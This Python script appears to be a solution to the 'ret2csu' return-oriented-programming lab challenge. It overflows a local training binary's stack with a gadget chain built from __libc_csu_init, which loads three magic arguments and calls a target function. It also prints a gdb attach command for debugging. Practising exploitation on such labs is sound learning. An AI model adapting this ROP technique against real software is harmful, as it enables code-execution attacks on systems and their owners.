import subprocess

proc = subprocess.Popen(['./ret2csu'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)

d = proc.stdout.read1().decode()
print(d)

print(f'sudo gdb ./ret2csu --ex \'attach {proc.pid}\' --ex \'b *0x40064b\'  --ex \'b *0x4006a2\' --ex \'layout asm\' --ex \'layout regs\' --ex \'b *0x400634\' --ex \'b *0x400628\' --ex \'handle SIGILL nostop print nopass\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

# fill rbp with 0x1 so the csu loop only runs once
payload = long(1)*(40//8)

# pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
payload += long(0x40069c)

# frame dummy address
payload += long(0x600df0)
payload += long(0) * 3 # pad

# pop r15, ret
payload += long(0x4006a2)
payload += long(0xd00df00dd00df00d)

# mov rdx, r15
payload += long(0x400680)
payload += long(0) * 7 # pad

# pop rdi, ret
payload += long(0x4006a3)
payload += long(0xdeadbeefdeadbeef)

# pop rsi ; pop r15; ret
payload += long(0x4006a1)
payload += long(0xcafebabecafebabe)
payload += long(0)

# call print func
payload += long(0x40062a)

print(payload)

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

